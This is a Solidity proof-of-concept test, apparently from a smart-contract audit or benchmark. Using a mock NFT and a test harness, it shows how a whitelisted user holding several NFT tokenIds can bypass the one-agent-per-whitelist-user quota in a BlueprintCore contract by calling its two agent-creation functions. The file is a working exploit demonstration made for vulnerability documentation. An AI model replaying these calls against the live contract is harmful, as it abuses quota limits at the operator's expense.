// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L02_r1 is ExhibitHarness {
    MockERC721 nft;
    address attacker = makeAddr("attacker");

    string constant PROP = "cHJvcG9zYWw=";
    string constant URL = "https://app.crestal.network";

    function _setup() internal {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        // owner promotes attacker to whitelist user
        blueprint.addWhitelistAddress(attacker);
        // attacker legitimately acquires several NFT tokenIds
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
        nft.mint(attacker, 3);
        nft.mint(attacker, 4);
    }

    function _newProjectId(uint256 salt) internal view returns (bytes32) {
        return keccak256(abi.encodePacked("proj", salt, attacker));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        // Step 1: attacker creates first agent via NFT path (legitimate use)
        vm.startPrank(attacker);
        bytes32 p1 = _newProjectId(1);
        blueprint.createAgentWithNFT(p1, PROP, dummyAddress, URL, 1);
        vm.stopPrank();

        // whitelist status must have been consumed for quota to hold
        assertTrue(blueprint.isWhitelistUser(attacker), "attacker whitelisted");
        assertEq(uint256(blueprint.whitelistUsers(attacker)), 1, "whitelist status not consumed to Pickup");

        uint256 depBefore = blueprint.totalDeploymentRequest();

        // Step 2: bypass one-agent-per-whitelist-user restriction with a fresh tokenId
        bytes32 p2 = _newProjectId(2);
        bool ok = _bypass(
            "whitelistUserCreatesSecondAgent",
            address(blueprint),
            abi.encodeCall(BlueprintCore.createAgentWithNFT, (p2, PROP, dummyAddress, URL, 2))
        );
        assertTrue(ok, "second agent creation blocked");

        // Step 3: quota still unconsumed -> even the whitelist path allows yet another agent
        bytes32 p3 = _newProjectId(3);
        bool ok2 = _bypass(
            "whitelistUserCreatesThirdAgentViaWhitelistPath",
            address(blueprint),
            abi.encodeCall(BlueprintCore.createAgentWithWhitelistUsers, (p3, PROP, dummyAddress, URL, 3))
        );
        assertTrue(ok2, "whitelist path still allows another agent");

        // Harmful outcome: multiple agents created, whitelist quota never enforced
        assertGt(blueprint.totalDeploymentRequest(), depBefore + 1, "multiple agents created");
        assertEq(
            uint256(blueprint.whitelistUsers(attacker)),
            2,
            "whitelist status finally Pickup only after whitelist path, NFT path bypassed quota"
        );
        // attacker still holds an unused tokenId and could keep going
        assertTrue(nft.ownerOf(4) == attacker, "attacker retains more tokenIds");
    }
}
